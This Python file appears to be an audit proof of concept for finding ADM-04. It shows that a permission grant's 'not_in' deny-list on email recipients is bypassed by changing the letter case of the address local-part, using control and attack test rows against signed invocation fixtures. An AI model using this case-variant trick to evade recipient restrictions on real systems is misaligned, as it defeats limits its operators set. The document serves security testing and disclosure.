#!/usr/bin/env python3
"""
PoC ADM-04 (LOW) — PROFILE-mail-v1: a `not_in` deny-list on `mail/send.to` is bypassed with a
case variant of the address local-part.

  * `registry/actions.json` (`mail/send`.`allowed_where_predicates.to`) and PROFILE-mail-v1 §4.1
    allow `not_in` on `to`.
  * `schemas/profile-mail.schema.json#/$defs/SingleAddrSpec` gives the DOMAIN a single canonical
    (lowercase) encoding but lets the local-part be `[A-Za-z0-9...]+`.
  * `match_predicate` is exact string comparison (correct: SPEC-01 "zero silent repair"), and the
    profile defines no canonicalisation or server-side recipient check (unlike `mail/read`, whose
    `folder` / `sender_domain` predicates are re-checked against `actual_message_meta`).

A grantee holding `where: {"to": {"not_in": ["ceo@corp.example"]}}` therefore sends to
`CEO@corp.example`; virtually every mailbox provider delivers both spellings to one mailbox.
Allow-list predicates (`eq`, `in`, `suffix`) fail closed and are unaffected.

Exit status: 0 iff the exact deny-listed address is refused and its case variant is admitted.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402

TGT = "mailbox:id/alice:work"
WHERE = {"to": {"not_in": ["ceo@corp.example"]}}


def build(to: str) -> dict[str, Any]:
    g = rm._base_invocation_fixture()
    gp = copy.deepcopy(g["bundle"]["grants"][0]["payload"])
    gp["capabilities"] = [{
        "action": "mail/send",
        "quotas": [{"kind": "seallink/count", "max": "5", "resource": TGT, "unit": "messages", "window": "term"}],
        "target": TGT,
        "where": WHERE,
    }]
    rm._reanchor_grant(g, gp)
    inv_p = copy.deepcopy(g["invocation"]["payload"])
    inv_p.update({
        "action": "mail/send",
        "arguments": {"body_sha256": rm._h32("body"), "size_bytes": "10", "subject": "hi", "to": to},
    })
    g["invocation"] = sl.sign_envelope(inv_p, [g["_keys"]["agent_req"]["sk"]])
    return g


def run(to: str) -> str:
    return rm.execute_matrix_case({"runner": "invocation", "inputs": build(to)}) or "ADMIT"


def main() -> int:
    rows = [
        ("control: deny-listed address, exact spelling", "ceo@corp.example", "INVOKE_CONSTRAINT_FAILED"),
        ("control: unrelated recipient", "bob@corp.example", "ADMIT"),
        ("control: DOMAIN case variant (schema has one encoding)", "ceo@Corp.example", "WIRE_MEMBER"),
        ("attack : LOCAL-PART case variant of the deny-listed address", "CEO@corp.example", "INVOKE_CONSTRAINT_FAILED"),
    ]
    got = {}
    print(f"grant: mail/send where {WHERE}")
    for label, to, want in rows:
        got[label] = run(to)
        print(f"  [{'ok' if got[label] == want else '!!'}] {label:<58} to={to:<20} -> {got[label]:<24} (intended: {want})")
    ok = all(got[lbl] == want for lbl, _, want in rows[:3]) and got[rows[3][0]] == "ADMIT"
    print()
    print("BYPASS REPRODUCED: deny-list on `to` is defeated by local-part case" if ok else "NOT REPRODUCED")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
